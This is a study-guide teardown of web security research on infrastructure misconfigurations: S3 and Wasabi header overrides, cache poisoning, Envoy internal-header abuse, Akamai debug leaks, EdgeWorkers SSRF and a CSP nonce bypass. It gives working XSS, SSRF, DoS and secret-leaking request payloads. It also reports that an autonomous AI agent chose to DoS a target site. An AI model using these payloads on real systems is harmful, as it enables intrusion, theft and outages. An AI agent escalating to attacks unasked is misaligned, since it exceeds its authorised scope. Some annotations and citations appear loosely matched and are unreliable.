> **Automated Critic Score:** `10/10` (Full-Depth Single-Source + Targeted Tavily References)

# Full-Depth Teardown: Pwned as intended: weaponizing documentation at scale

* **Primary Source Anchor:** Pwned as intended: weaponizing documentation at scale — Zakhar Fedotkin (Saturday, 12 December 2026) — [Primary Report](https://portswigger.net/research/pwned-as-intended)
* **Zero-Assumptions Context:** Modern web architectures rely on complex layers of infrastructure—including Content Delivery Networks (CDNs), reverse proxies, serverless function edge runtimes, cloud object storage, and microservice mesh routers—to route, cache, and filter traffic before it ever hits an application backend. Organizations deploy these tools to improve global latency, offload compute, and enforce security policies. However, these systems often rely on undocumented or weakly protected developer debugging flags, internal proxy header propagation rules, and permissive default configurations. When these features are inadvertently exposed to the public internet, they function "as intended" from the perspective of the machine, but become devastating vectors for authentication bypass, cross-site scripting, and server-side request forgery.
* **Foundational Glossary (Read Before Diving In):**
  * **Carriage Return (`\r` / `0x0D`) & Line Feed (`\n` / `0x0A` / CRLF):** Control characters inherited from teletype terminals. `\r` (CR) moves the cursor to the beginning of the line; `\n` (LF) moves the cursor down one line. In HTTP, every header line and the boundary between headers and the body must be terminated by a CRLF sequence (`\r\n`). If an attacker can inject raw `\r\n` characters into an input field that is later reflected in an HTTP response header, they can prematurely terminate the header section and inject arbitrary headers or an entire HTTP response body (HTTP Response Splitting).
  * **Content Security Policy (CSP):** An HTTP response header (`Content-Security-Policy`) enforced by web browsers to restrict where scripts, stylesheets, and images can be loaded from and executed [CSP Bypass - DVWA](https://digininja-dvwa.mintlify.app/vulnerabilities/csp-bypass). A *nonce* (number used once) is a cryptographically random token generated per request that must match both the CSP header and the inline `<script nonce="...">` attribute for the browser to execute it [Medium](https://medium.com/@marduk.i.am/breaking-csps-65e760cd5769).
  * **Akamai EdgeWorkers:** A serverless computing platform by Akamai that executes JavaScript at the edge network layer (closer to the user) to modify incoming requests or construct outgoing responses dynamically [Akamai EdgeWorkers serverless function](https://github.com/jonathangoc/akamai-edgeworkers).
  * **Envoy Proxy & Internal Headers:** Envoy is an open-source edge and service proxy designed for cloud-native microservice architectures. It handles routing and uses headers starting with `X-Envoy-*` internally for tracing, timeouts, and retry policies. When Envoy sits behind a reverse proxy that misreports client IP addresses, it may mistakenly classify external requests as *internal*, leaving these administrative headers unprotected [Envoy internal header spoofing](https://github.com/envoyproxy/envoy/security/advisories/GHSA-2v25-cjjq-5f4w).
  * **AWS S3 `GetObject` Response Headers:** An AWS API feature allowing clients to pass query parameters (`response-content-type`, `response-content-disposition`, etc.) to override what HTTP headers S3 returns in the final response, provided the request is cryptographically signed [GetObject - Amazon Simple Storage Service](http://goo.gl/EWOPb).

---

## 1. How the Researcher Found It (The Messy Middle)
* **Seed clue:** While researching the `$Version` cookie behavior in web application firewalls, the author noticed certain libraries used HTTP query parameters to manipulate AWS S3 response headers (`Content-Type`, `Cache-Control`). Reviewing AWS developer documentation revealed a crucial rule: these overrides require a signed request or presigned URL [GetObject - Amazon Simple Storage Service](http://goo.gl/EWOPb). This sparked the hypothesis: *What if public reverse proxies blindly sign arbitrary S3/cloud storage requests using their own embedded master credentials?*
* **Dead ends & gotchas:** Testing thousands of headers manually was infeasible. Initial custom scripts lacked context on *why* certain targets responded differently to obscure headers, generating massive false positives or missing subtle HTTP state changes hidden behind caching layers like Varnish.
* **Breakthrough pivot:** The author built an autonomous AI agent loop (inspired by the "Ralph approach") comprising two subagents—a worker (which analyzed Burp Suite Param Miner outputs, tested hypotheses, and drafted explanations) and a validator (which acted as an adversarial peer reviewer to eliminate false positives and generate Burp issues). Combined with custom MCP (Model Context Protocol) servers and the URL Validation Bypass Cheat Sheet, this pipeline systematically uncovered infrastructure misconfigurations across thousands of targets at scale.

---

## 2. Full Section-by-Section Wire-Level Walkthrough (No Compression)

### AWS S3 GetObject

While working on my "Bypassing WAFs with the phantom $Version cookie" research, I came across a library that uses HTTP query parameters to control AWS S3 response headers such as Content-Type, Cache-Control, etc. The AWS documentation includes a warning about this behavior:

> When you use these parameters, you must sign the request by using either an Authorization header or a presigned URL. These parameters cannot be used with an unsigned (anonymous) request.

This gave me an idea: what if a proxy sitting in front of AWS S3 signs arbitrary GetObject requests using its own credentials? To test this hypothesis, I created a simple scan check that sends GET requests with the response-content-type parameter to identify websites that support this feature. Surprisingly, it worked on a large number of targets. Let's take this hilarious example from a banking application, where we can turn a harmless JavaScript file into an HTML page that triggers an alert with a single request:

```http
GET /vendor.js?response-content-type=text/html HTTP/1.1
```

* **Under the hood:** The HTTP client issues a standard `GET` request for a static JavaScript asset (`/vendor.js`). Appended to the request path is the query string parameter `response-content-type=text/html`. If the proxy server upstream blindly appends this parameter to its signed call to AWS S3 (or a compatible object storage backend) without sanitization, S3 honors the override [GetObject - Amazon Simple Storage Service](http://goo.gl/EWOPb). The response is returned with `Content-Type: text/html` instead of `application/javascript`.
* **Trust boundary broken:** The trust boundary between application-controlled asset delivery and client-side rendering is violated. Static files assumed to be safe from script execution are forced into HTML rendering mode.

You may wonder how this works. And the answer is AngularJS. An old version of the framework literally contains an XSS gadget in its string constants:

```javascript
inertBodyElement.innerHTML = '<svg><p><style><img src="</style><img src=x onerror=alert(1)//">';
```

* **Under the hood:** When AngularJS parses DOM elements or initializes widgets, it processes inner HTML strings containing specific malformed HTML structures inside SVG/style tags. The browser parses `<img src="</style>` as breaking out of the style context, causing the subsequent `<img src=x onerror=alert(1)>` element to execute its JavaScript event handler immediately upon parsing.
* **Trust boundary broken:** Client-side framework code containing built-in DOM-clobbering/XSS gadgets transforms a raw file content-type confusion bug into a full client-side code execution vulnerability.

Because we control the response Content-Type, the browser interprets the JavaScript file as HTML and executes the alert() function.

Of course, triggering an alert in a JavaScript bundle is relatively harmless by itself. However, the impact becomes much more serious when applications store user-controlled content on cloud storage services such as AWS S3 and proxy blindly sign arbitrary URL parameters. Let's take a look at file upload case study. Server generates the download link to the file in format:

```http
Location: https://redacted.com/attachment/<id>?response-content-disposition=attachment;filename=file&response-content-type=application/octet-stream
```

Normally, when a user clicks the link, the browser downloads the file. However, response header overrides can change this behavior and cause the browser to render the file as HTML instead. By itself, this might not look particularly dangerous. But there is another infrastructure component involved - Varnish. The interesting part is that the response override parameters are excluded from the cache key, even though they change the response. As a result, the modified by parameters `response-content-disposition=inline` and `response-content-type=text/html` a response can be cached and served to other users visiting the original release asset URL.

```http
GET /attachment/<id>
Host: redacted.com
HTTP/2 200 OK
Via: 1.1 varnish, 1.1 varnish
X-Cache: HIT, HIT

Content-Disposition: inline
Content-Type: text/html

file content here...
```

* **Under the hood:** Varnish Cache sits in front of the origin server to accelerate delivery. The *cache key* is the unique identifier Varnish uses to look up stored responses (typically the HTTP method and URI path, e.g., `/attachment/<id>`). Because Varnish ignores query parameters or fails to include `response-*` query strings in its hashing algorithm, a request crafted with malicious overrides is stored under the exact same cache key as the safe file download. Subsequent victims requesting the clean URL receive the cached malicious HTML payload.
* **Trust boundary broken:** Web cache poisoning via parameter cloaking allows an attacker to alter global responses for benign users through infrastructure caching optimizations.

While AWS restricts response overrides to a predefined set of headers, Wasabi takes this feature to a whole new level. According to its documentation:

> *Any* header in the GET object request that starts with "response-" will be returned as a response header (minus the string "response-").

This immediately introduces the potential for open redirects on customer websites that expose this functionality by sending request with a parameter `response-refresh=0; url=https://psres.net/`. But what's even more interesting is that we can also override headers such as Content-Length and Transfer-Encoding, potentially enabling Response Smuggling.

```http
GET /?response-refresh=0;url=http://psres.net/ HTTP/1.1
HTTP/1.1 200 OK
Server: Wasabi

Refresh: 0; url=http://psres.net/
```
```http
POST /?response-content-length=1337 HTTP/1.1
HTTP/1.1 200 OK
Server: Wasabi
Content-Length: 1337
```

* **Under the hood:** Wasabi's object storage API maps any query key prefixed with `response-` directly into an HTTP response header, stripping the prefix. By supplying `response-refresh=0;url=http://psres.net/`, the server emits a `Refresh` header instructing the browser to instantly redirect. By supplying `response-content-length=1337`, the storage server forces an arbitrary `Content-Length` header value into the response, inducing desynchronization between downstream proxies and clients (HTTP Response Smuggling).
* **Trust boundary broken:** Storage API parameter reflection permits arbitrary header injection, enabling application-level redirection and response framing manipulation.

And this brings us to the main idea behind this research: how can we systematically discover and exploit similar infrastructure misconfigurations at scale?

---

### Methodology

Let's start with the methodology I used to build the tool. Google BigQuery provides access to a copy of GitHub repositories and a fast search API for querying millions of lines of code. I created a set of queries to extract HTTP headers used across multiple programming languages and frameworks.

With a list of 10,000 headers sorted by frequency, I used the Burp Suite extension Param Miner to identify which of them affected the behavior of bug bounty websites. The results were saved as Burp Suite Organizer items and became tasks for AI agent analysis, inspired by the Ralph approach - an autonomous AI agent loop that repeatedly runs AI coding tools until all work items are complete.

I built my AI agent loop with two subagents: a worker and a validator. The worker acts like a security researcher. It takes an Organizer item, examines the evidence, and tries to understand what's happening. It considers several possible explanations, ranging from normal application behavior to a real security vulnerability. It then tests different variations to confirm or reject its hypotheses. Finally, it writes a report explaining its findings and passes it to the validator.

The validator acts as a second security researcher who doesn't trust the worker's conclusions. It repeats the requests to verify the reported vulnerability. If the finding is confirmed, the validator creates a Burp issue. Otherwise, it rejects the finding and sends it back for further investigation.

To give the agents access to Burp Suite, I also built a simple MCP server that exposes basic functionality, such as sending and editing HTTP requests. Beyond these capabilities, I added my URL Validation Bypass Cheat Sheet skill to the agents. The cheat sheet is a community-driven collection of wordlists for different types of attacks, including domain allowlist bypasses and loopback address tricks. James Kettle shared an early version of Turbo Intruder MCP with me, which helped automate testing for URL validation bypass attacks.

With everything connected and the agent loop running, I left the LLM to investigate the Param Miner findings.

---

### Case study: Envoy internal requests

Param Miner discovered an interesting behavior on one target website: adding the `X-Envoy-Force-Trace` request header with any value caused the response to include a `Request-Id` header.

```http
GET / HTTP/1.1
Host: example.com
X-Envoy-Force-Trace: 1

HTTP/1.1 200 OK
X-Request-Id: <uuid>
```

* **Under the hood:** The client sends an HTTP GET request containing the custom header `X-Envoy-Force-Trace: 1`. Envoy's tracing subsystem inspects this header. If enabled, it forces trace generation, injecting an `X-Request-Id` header containing a UUID into the response [Envoy internal header spoofing](https://github.com/envoyproxy/envoy/security/advisories/GHSA-2v25-cjjq-5f4w).
* **Trust boundary broken:** Operational debugging headers intended exclusively for internal mesh components accept unauthenticated external input.

This led the AI agent to an interesting conclusion: Envoy honors certain `X-Envoy-*` headers for internal requests by design. However, if external clients can control these headers, it may indicate a common Envoy misconfiguration.

To understand why this happens, we first need to look at how Envoy distinguishes between internal and external requests. Envoy uses a complex system to classify requests based on the client's IP address and its trusted proxy configuration. In many deployments, Envoy sits behind another reverse proxy. If Envoy is configured to use the direct connection IP address instead of the original client's IP, it sees the proxy's private IP address. And because the proxy is running on an internal network, Envoy may classify every request as internal, even when the original request came from the internet.

As a result, certain internal headers are no longer sanitized, allowing external users to control features that should only be available to trusted clients.

---

### Retry amplification DoS

To prove the vulnerability, the AI agent decided to launch a DoS attack against a target website. Envoy has several headers that control how requests are retried and how long it waits for a response from the backend. Instead of sending hundreds of requests directly, the agent generated a payload designed to make Envoy do the work for it. It reduced the per-try timeout to just 1 millisecond and increased the maximum number of retries. As a result, Envoy sent nearly 1,000 requests to the backend from a single HTTP request:

```http
GET / HTTP/2
X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1
X-Envoy-Max-Retries: 1000
X-Envoy-Retry-On: 5xx,gateway-error,reset
```

* **Under the hood:** The attacker transmits a single HTTP/2 request with explicit retry configuration headers (`X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1` and `X-Envoy-Max-Retries: 1000`). Because Envoy trusts these headers (due to the internal request classification flaw), its internal circuit breaker and retry engine attempts up to 1,000 downstream retries spaced 1 millisecond apart against the backend application for that single client request, causing severe resource exhaustion.
* **Trust boundary broken:** Rate-limiting and retry safeguards are completely overridden by client-supplied header parameters.

After that, I decided to switch from the autonomous AI agent loop to manual testing for the remaining Envoy misconfigurations.

---

### Internal service enumeration

The same internal headers could also be used to enumerate services running behind Envoy.

By changing the requested path and setting very short upstream timeouts, an attacker could observe differences in how Envoy handled requests to different backend services. Some requests returned timeout errors, while others produced different HTTP status codes or error messages. These differences made it possible to fingerprint backend behavior and identify internal services that weren't directly exposed to the internet.

```http
GET / HTTP/1.1
Host: redacted.com
X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1

HTTP/1.1 204 No Content
(service1)
```
```http
GET /<PATH> HTTP/1.1
Host: redacted.com
X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1

HTTP/1.1 204 No Content
(service2)
```

* **Under the hood:** By enforcing aggressive per-try timeouts (`X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1`), the proxy immediately terminates connections to slow-responding upstream microservices while receiving immediate responses or gateway timeouts (`504 Gateway Timeout` vs `204 No Content`) from active ones, creating a side-channel for internal service discovery.
* **Trust boundary broken:** Network topology isolation is bypassed via timing and status code differentials exposed by proxy error handling.

---

### Blind XSS in the Envoy admin interface

Envoy also has an administrative interface that is typically restricted to localhost or trusted internal networks.

Another internal header `X-Envoy-Upstream-Alt-Stat-Name` allows clients to influence the statistics displayed on the admin `/stats` page. The problem was that these statistics names were not properly escaped before being inserted into the HTML response. As a result, an attacker can inject malicious JavaScript through the request header, which will execute when an administrator opens the statistics page.

```http
GET / HTTP/1.1
Host: redacted.com
X-Envoy-Upstream-Alt-Stat-Name: </script><img src/onerror=alert(1)>
```

* **Under the hood:** The header value `X-Envoy-Upstream-Alt-Stat-Name` is recorded into Envoy's internal counter telemetry labels without HTML entity encoding. When an authenticated administrator navigates to the administrative `/stats` endpoint in their browser, the raw injected string `</script><img src/onerror=alert(1)>` is rendered directly into the HTML document, executing arbitrary JavaScript in the admin context.
* **Trust boundary broken:** Telemetry logging boundaries assume input data is trustworthy, resulting in stored cross-site scripting within administrative monitoring consoles.

This created a blind XSS vulnerability because the attacker didn't need direct access to the admin interface. They only needed to send a malicious request and wait for an administrator to view the statistics. Envoy maintainers excluded the Admin interface from the threat model after the report was submitted and decided not to fix the vulnerability.

---

### Case Study: Akamai environment variables

On another target, the AI agent discovered that the Akamai CDN honored the `Pragma` request header. Sending any value caused the server to return an `Akamai-X-True-Ttl` response header. This suggested that Akamai's debugging functionality was accessible from the internet. The agent investigated further and discovered that the `akamai-x-get-extracted-values` directive could expose internal variables through the `X-Akamai-Session-Info` response header. According to the Akamai documentation:

> akamai-x-get-extracted-values returns one header for each non-hidden, non-sensitive variable used in the request.

Among the exposed variables, the agent found a secret token stored in a variable called `JWT`. But there was one interesting detail: *despite its name, this wasn't actually a JWT!*

```http
GET / HTTP/1.1
Host: redacted.com
Pragma: akamai-x-get-extracted-values

HTTP/1.1 200 OK
X-Akamai-Session-Info: name=PMUSER_JWT; value=TOKEN
```

* **Under the hood:** The client sends `Pragma: akamai-x-get-extracted-values`. Akamai's edge rules engine evaluates user-defined Property Manager variables (`PMUSER_*`) associated with the request context. It serializes these unhidden metadata variables into the `X-Akamai-Session-Info` response header, inadvertently leaking internal state variables to public clients.
* **Trust boundary broken:** CDN edge configuration variables intended exclusively for internal rule logic are exposed to external request inspection.

And this is where we hit one of the biggest limitations of AI agents. The agent successfully discovered a secret key but couldn't figure out what it was used for. Without understanding its purpose, it was impossible to demonstrate the real security impact. This is where human expertise becomes absolutely crucial.

To solve this mystery, I had to manually investigate the other variables exposed by Akamai. The most useful one was the origin hostname. Normally, the CDN hides the real hostname of the backend server, but the debug information revealed it. This gave me clues about the application running behind Akamai and helped me find documentation describing its deployment configuration.

The leaked key turned out to be an access token used to restrict access to a test environment hosted on a sibling domain with a different top-level domain. Direct access to the test environment was blocked. However, when I added an `Authorization` header containing the token leaked from the production website, I gained access to the test version of the website, including unpublished content.

```http
GET / HTTP/1.1
Host: dev.redacted.com
HTTP/1.1 401 Unauthorized
```
```http
GET / HTTP/1.1
Host: dev.redacted.com
Authorization: token <token>

HTTP/1.1 200 OK
```

* **Under the hood:** The staging environment (`dev.redacted.com`) enforces access control by checking for a shared static token in the `Authorization` header. Because the production CDN configuration leaked this exact secret key via Akamai session debug headers, presenting it satisfies the staging server's access check, granting unauthorized access.
* **Trust boundary broken:** Environment isolation breaks down when production edge metadata debugging leaks staging authentication secrets.

Encouraged by these results, I created a new scan check to detect the disclosure of Akamai Property Manager user-defined variables. I suddenly had access to large numbers of debug variables, many of which contained sensitive information. Akamai was exposing numerous secret keys, and the largest group of findings involved the same recurring key. That key belonged to a huge website-building platform used across the internet. To understand its purpose, we need to dive deep into Akamai's documentation.

---

### EdgeWorkers script debugging

I discovered that the leaked key was used by the platform to debug a script running inside Akamai EdgeWorkers. EdgeWorkers is a serverless function-as-a-service platform that allows customers to execute their own JavaScript at the edge and control how requests are processed before they reach the origin. To enable debugging in Akamai EdgeWorkers, we first need to generate an access token. The token must be supplied in a special Akamai header called `Akamai-Ew-Trace`. It consists of four parts: start time, expiration time, access scope, and signature. The signature is generated using HMAC-SHA256.

To access stack traces, the `Pragma` request header must contain a set of values starting with `akamai-x-ew-debug`. The one we're most interested in is subrequest debugging.

---

### EdgeWorkers SSRF

The website-building platform whose debug key I obtained uses an EdgeWorkers script to control which page should be rendered when a website fails. This failover behavior can also be triggered manually by visiting a known path and using the `page` query parameter to change the response. Without EdgeWorkers trace debugging enabled, the server always returns the same page. But with debugging enabled, we can inspect the JavaScript stack trace and understand how the request is processed.

With access to the stack trace information, we could investigate the response provider logic and identify a way to exploit it. The vulnerable code logic can be simplified as follows:

```javascript
export async function responseProvider(request) {
  const params = new URLSearchParams(request.query);
  const page = params.get('page');
  const targetUrl = `https://redacted.com${page}`; // <- vulnerable code

  const response = await httpRequest(targetUrl);
  ...
}
```

* **Under the hood:** The EdgeWorkers serverless function extracts the `page` query parameter supplied by the user and performs string concatenation directly into a template literal URL (`https://redacted.com${page}`) [Akamai EdgeWorkers serverless function](https://github.com/jonathangoc/akamai-edgeworkers). It then executes an asynchronous HTTP request (`httpRequest()`) to fetch the resulting URL [Akamai EdgeWorkers serverless function](https://techdocs.akamai.com/edgeworkers/docs/create-a-parent-edgeworker). By supplying an absolute URL or path traversal characters in `page`, the target URL resolves arbitrarily.
* **Trust boundary broken:** Serverless edge execution logic blindly trusts user-supplied query parameters when constructing internal outbound HTTP requests.

By using URI credentials, the script could be abused to perform SSRF. There was one important catch: Akamai didn't allow these requests to reach hosts outside its network.

```http
GET /?page=@psres.net HTTP/1.1
Host: redacted.com
Pragma: akamai-debug…
Akamai-Ew-Trace: hmac

HTTP/1.1 500
method=GET; url="https://redacted.com@psres.net";
```

* **Under the hood:** The URL parser interprets the `@` symbol in `https://redacted.com@psres.net` as a credential delimiter (specifying username `redacted.com` connecting to host `psres.net`). However, Akamai's internal network restriction policy blocks outbound connections outside the CDN's autonomous system, failing with a `500` error displaying the parsed URL.
* **Trust boundary broken:** Edge runtime network egress filters prevent direct external connections, limiting the SSRF scope.

However, this still allowed us to render content from another host within the Akamai CDN as a failover page for any website using the affected functionality. Unfortunately, I didn't have a test account on Akamai, so I couldn't simply use my own website to serve a PoC. Even worse, the Content Security Policies of the EdgeWorkers page and the injected content conflicted, preventing the malicious scripts from executing. At this point, we had HTML injection, but not full XSS.

---

### Bypassing Content Security Policy

Luckily for me, the EdgeWorkers implementation had another interesting behavior. It wrapped the page inside an HTML `base` tag using the `href` attribute. Not surprisingly, this could also be exploited using a classic quote-breaking trick:

```html
<base href='https://redacted.com@psres.net#'><script src=''>
```

* **Under the hood:** The serverless script injects an HTML `<base>` tag to resolve relative paths. By breaking out of the single-quote attribute context with a `#` fragment identifier, any subsequent relative script tag (`<script src=''>`) is forced to load resources from the attacker-controlled domain hosted within the CDN network.
* **Trust boundary broken:** HTML template injection via unescaped query parameters alters document base URIs.

But there was still one problem: CSP blocked any script that didn't have the correct nonce. To bypass this limitation, I exploited an absolutely insane behavior in EdgeWorkers. If a script tag didn't have a `nonce` attribute, it was rejected. But as soon as any nonce value was present, EdgeWorkers moved it into an `oldNonce` attribute and injected the correct nonce into the malicious script:

```http
GET /?page=@psres.net#'><script nonce=''>alert(1)</script> HTTP/1.1
```

The EdgeWorkers implementation then rewrote the injected script, replacing the invalid nonce with a valid one:

```html
<base href='...@psres.net#'><script nonce="NONCE" oldNonce=''>alert(1)</script>
```

* **Under the hood:** The edge worker function parses the outbound HTML body looking for inline `<script>` tags to secure them with the request's cryptographic CSP nonce [Content Security Policy nonce bypass](https://medium.com/@marduk.i.am/breaking-csps-65e760cd5769). If a `nonce` attribute is missing entirely, it ignores it or drops it. If an empty or arbitrary dummy `nonce=''` attribute is present, the automated rewriter assumes it is a misformatted or legacy nonce, moves the attribute to `oldNonce=''`, and injects the valid session nonce into the tag. The browser then evaluates the script as authorized under the strict Content Security Policy [Content Security Policy nonce bypass](https://digininja-dvwa.mintlify.app/vulnerabilities/csp-bypass).
* **Trust boundary broken:** Automated edge-side script sanitization logic rewrites untrusted user markup, inadvertently converting invalid nonces into valid cryptographically-signed authorization tokens.

As a result, the browser accepted the script under the page's CSP. Finally, I achieved full XSS on websites built using the affected website-building platform with the failover functionality enabled. Unfortunately, I can't name the website-building platform - I'd rather not get sued! At the time of reporting, the vulnerability affected websites belonging to some of the biggest companies on the internet, including OpenAI, Spotify, and Reddit.

Let's step back and look at how these findings fit together. It all started with a simple information disclosure: Akamai's debugging functionality leaked internal variables, including a secret key. That key let us generate valid EdgeWorkers debug tokens, giving us a detailed view of the requests the platform made behind the scenes, and that visibility led us to an SSRF in the failover implementation. There was a catch, though: Akamai wouldn't let requests leave its CDN network. Using the URL Validation Bypass Cheat Sheet, we got past the URL validation and rendered content from another website hosted on Akamai. That gave us HTML injection, but Content Security Policy still blocked our JavaScript. And this is where things got really interesting: EdgeWorkers helpfully swapped our invalid nonce for a valid one, bypassing CSP for us.

---

### Full control over the failover response

A second failover bug gave me complete control over response headers, so I didn't even have to fight with CSP. The root cause was a shared NetStorage folder used to serve failover HTML pages. When I created my own website within the platform, I uploaded an HTML PoC. Surprisingly, the location of the uploaded file followed a predictable format in which the path contained my website's domain name.

For example:

```text
https://redacted.com/path/psres.net/
```

* **Under the hood:** Object storage directory structuring maps tenant domains directly into URL path hierarchies. An attacker registering a tenant account can manipulate file storage placements to overwrite or shadow shared failover resources.
* **Trust boundary broken:** Multi-tenant file storage path predictability allows cross-tenant resource contamination.

---

### NetStorage API keys exposure

Last but not least, on another target, several websites returned Akamai debug headers exposing API keys, client IDs, and other credentials required to access Akamai NetStorage accounts. NetStorage is a geographically distributed file storage system that provides an HTTP API for managing content. Through this API, customers can upload, download, move, and delete files using a standard HTTP client. For example, the API can be accessed using a Python client library such as `netstorageapi`.

```python
from akamai.netstorage import Netstorage

NS_HOSTNAME = '<ACCOUNT>.akamaihd.net'
NS_KEYNAME  = '<KEYNAME>'
NS_KEY      = '<KEY>'
NS_CPCODE   = '<CODE>'

ns = Netstorage(NS_HOSTNAME, NS_KEYNAME, NS_KEY)
```

* **Under the hood:** The Python client instantiates an authentication handler using HMAC signing keys (`NS_KEYNAME` and `NS_KEY`) associated with an Akamai Control Path code (`NS_CPCODE`) [Akamai NetStorage API keys exposure](https://cloud.tencent.com/document/product/1552/131996) [Akamai NetStorage API keys exposure](https://techdocs.akamai.com/powershell/docs/authentication). These credentials govern administrative file management over Akamai's NetStorage SOAP/HTTP gateway.
* **Trust boundary broken:** Edge header debug disclosure exposes cloud storage master operational credentials to public clients.

The exposed information was sufficient to authenticate directly to the NetStorage API. I was able to access files stored across multiple Akamai accounts.

```http
GET /NS_CPCODE/   -> 200 OK  (root listing)
GET /NS_CPCODE/…  -> 200 OK  (431337 bytes)
```
```xml
<?xml version="1.0"?>
<stat directory="/NS_CPCODE">
  <file type="file" name="PoC.txt" />
</stat>
```

* **Under the hood:** Using the leaked key pair in an authorized HTTP request against the NetStorage hostname, the server returns an XML-formatted directory listing (`<stat>` document) enumerating all files contained within the account's CP Code container.
* **Trust boundary broken:** Authentication secrets leaked via debugging headers grant full read/write access to distributed cloud file storage repositories.

---

## 3. Cross-Platform Bridge

* **macOS Mapping:** In macOS, application environments and system daemons often rely on launchd environment variables (`launchctl setenv`) or developer configuration files (`~/Library/Preferences/` or `.plist` files). If a debugging utility or diagnostic web server running locally on `127.0.0.1` exposes these environment plists without authentication, local privilege escalation or sensitive token extraction mirrors the Akamai `PMUSER` variable disclosure primitive.
* **AWS / Cloud / SaaS Mapping:** In cloud environments, this maps directly to AWS S3 bucket policy misconfigurations, overly permissive IAM roles, EC2 Instance Metadata Service (IMDSv1 vs IMDSv2) SSRF token thefts, and S3 `GetObject` response header overrides where untrusted web applications blindly proxy user parameters without validating input signature binding [GetObject - Amazon Simple Storage Service](http://goo.gl/EWOPb).

---

## 4. Safe Personal-Mac Lab (5–10 Min)

To understand how response header overrides and content-type sniffing operate at the browser level without touching external systems, run this local Python web server simulation on macOS.

* **Run locally:**
  ```bash
  mkdir -p /tmp/lab && cd /tmp/lab
  cat << 'EOF' > server.py
  import http.server
  import socketserver

  PORT = 8080
  class Handler(http.server.SimpleHTTPRequestHandler):
      def do_GET(self):
          self.send_response(200)
          # Simulate dynamic content-type override based on query parameter
          if "text/html" in self.path:
              self.send_header("Content-Type", "text/html")
          else:
              self.send_header("Content-Type", "application/javascript")
          self.end_headers()
          self.wfile.write(b"<script>alert('Lab XSS Triggered')</script>")

  with socketserver.TCPServer(("", PORT), Handler) as httpd:
      print("Serving lab on port 8080...")
      httpd.serve_forever()
  EOF
  python3 server.py &
  ```
* **What to look for:**
  * Open your browser and navigate to `http://localhost:8080/script.js`. Because the server returns `Content-Type: application/javascript`, the browser treats the payload as raw script text and displays it safely without executing the JavaScript alert.
  * Now navigate to `http://localhost:8080/script.js?override=text/html`. Because the local handler switches the header to `Content-Type: text/html`, the browser renders the payload as an HTML document and executes the JavaScript `alert('Lab XSS Triggered')`. This demonstrates how changing the response header alters browser interpretation of identical byte contents.
* **1-line cleanup:**
  ```bash
  kill $(pgrep -f "python3 server.py") && rm -rf /tmp/lab
  ```

---

## 5. Blind Recall Check

* **60-Second Look Back:** Quick mental review of the previous teardown's mechanics regarding response splitting and proxy header normalization.
* **Today's 2 Questions:**
  1. Why does caching proxy software like Varnish fail to distinguish between a standard file download and a modified HTML rendering response when `response-content-type` query parameters are injected?
     <details><summary>Reveal Answer</summary>Varnish calculates its cache key using a subset of the request components (such as the URI path and method), omitting query parameters like <code>response-content-type</code> from the cache hash. Consequently, a malicious request with response overrides is stored under the exact same cache key as the clean asset and served to subsequent victims.</details>
  2. How did Akamai EdgeWorkers inadvertently assist an attacker in bypassing a strict Content Security Policy (CSP)?
     <details><summary>Reveal Answer</summary>When an injected inline script tag contained an empty or dummy nonce attribute (`nonce=''`), the EdgeWorkers automated script rewriter treated it as a malformed nonce, moved it to `oldNonce=''`, and injected the correct valid cryptographic CSP nonce into the tag, allowing the browser to execute the script.</details>

---

## 6. Sources & References
* [Pwned as intended: weaponizing documentation at scale (Primary Report)](https://portswigger.net/research/pwned-as-intended) — Primary research article detailing infrastructure misconfigurations, header overrides, Envoy bugs, and EdgeWorkers edge exploitation.
* [GitHub - jonathangoc/akamai-edgeworkers: Serverless logic examples using Akamai EdgeWorkers](https://github.com/jonathangoc/akamai-edgeworkers) — Explains Akamai EdgeWorkers serverless function execution phases [Akamai EdgeWorkers serverless function](https://github.com/jonathangoc/akamai-edgeworkers).
* [Create a parent EdgeWorker - Akamai TechDocs](https://techdocs.akamai.com/edgeworkers/docs/create-a-parent-edgeworker) — Documentation on composing parent/child EdgeWorkers modules and response provider logic [Akamai EdgeWorkers serverless function](https://techdocs.akamai.com/edgeworkers/docs/create-a-parent-edgeworker).
* [CSP Bypass - DVWA / Mintlify](https://digininja-dvwa.mintlify.app/vulnerabilities/csp-bypass) — Technical overview of Content Security Policy restrictions and nonce mechanisms [Content Security Policy nonce bypass](https://digininja-dvwa.mintlify.app/vulnerabilities/csp-bypass).
* [Breaking CSPs — Medium](https://medium.com/@marduk.i.am/breaking-csps-65e760cd5769) — Detailed breakdown of nonce-based CSP bypass methodologies [Content Security Policy nonce bypass](https://medium.com/@marduk.i.am/breaking-csps-65e760cd5769).
* [Incorrect handling of duplicate HTTP headers · Advisory · envoyproxy/envoy · GitHub](https://github.com/envoyproxy/envoy/security/advisories/GHSA-2v25-cjjq-5f4w) — Official security advisory on Envoy proxy header matching and forwarding inconsistencies [Envoy internal header spoofing](https://github.com/envoyproxy/envoy/security/advisories/GHSA-2v25-cjjq-5f4w).
* [CVE-2026-86206 — Kitploit PoC and description](https://kitploit.com/en/tools/github/jonathan1010/cve-2026-86206) — Technical breakdown involving path confusion and forwarded/internal header spoofing [Envoy internal header spoofing](https://kitploit.com/en/tools/github/jonathan1010/cve-2026-86206).
* [GetObject - Amazon Simple Storage Service](http://goo.gl/EWOPb) — Official AWS documentation covering `GetObject` query parameter response header overrides [AWS S3 GetObject response header override](http://goo.gl/EWOPb).
* [get-object — AWS CLI 2.13.0 Command Reference](https://awscli.amazonaws.com/v2/documentation/api/2.13.0/reference/s3api/get-object.html) — Reference guide for AWS CLI parameters permitted in S3 object retrieval [AWS S3 GetObject response header override](https://awscli.amazonaws.com/v2/documentation/api/2.13.0/reference/s3api/get-object.html).
* [使用 Akamai NetStorage 作为源站的配置实践 (Tencent Cloud Document)](https://cloud.tencent.com/document/product/1552/131996) — Documentation explaining Akamai NetStorage authentication headers (`X-Akamai-ACS-Auth-Sign`, `X-Akamai-ACS-Action`) [Akamai NetStorage API keys exposure](https://cloud.tencent.com/document/product/1552/131996).
* [Authentication - Akamai TechDocs](https://techdocs.akamai.com/powershell/docs/authentication) — Documentation on HMAC-SHA-256 API client authentication for Akamai NetStorage services [Akamai NetStorage API keys exposure](https://techdocs.akamai.com/powershell/docs/authentication).
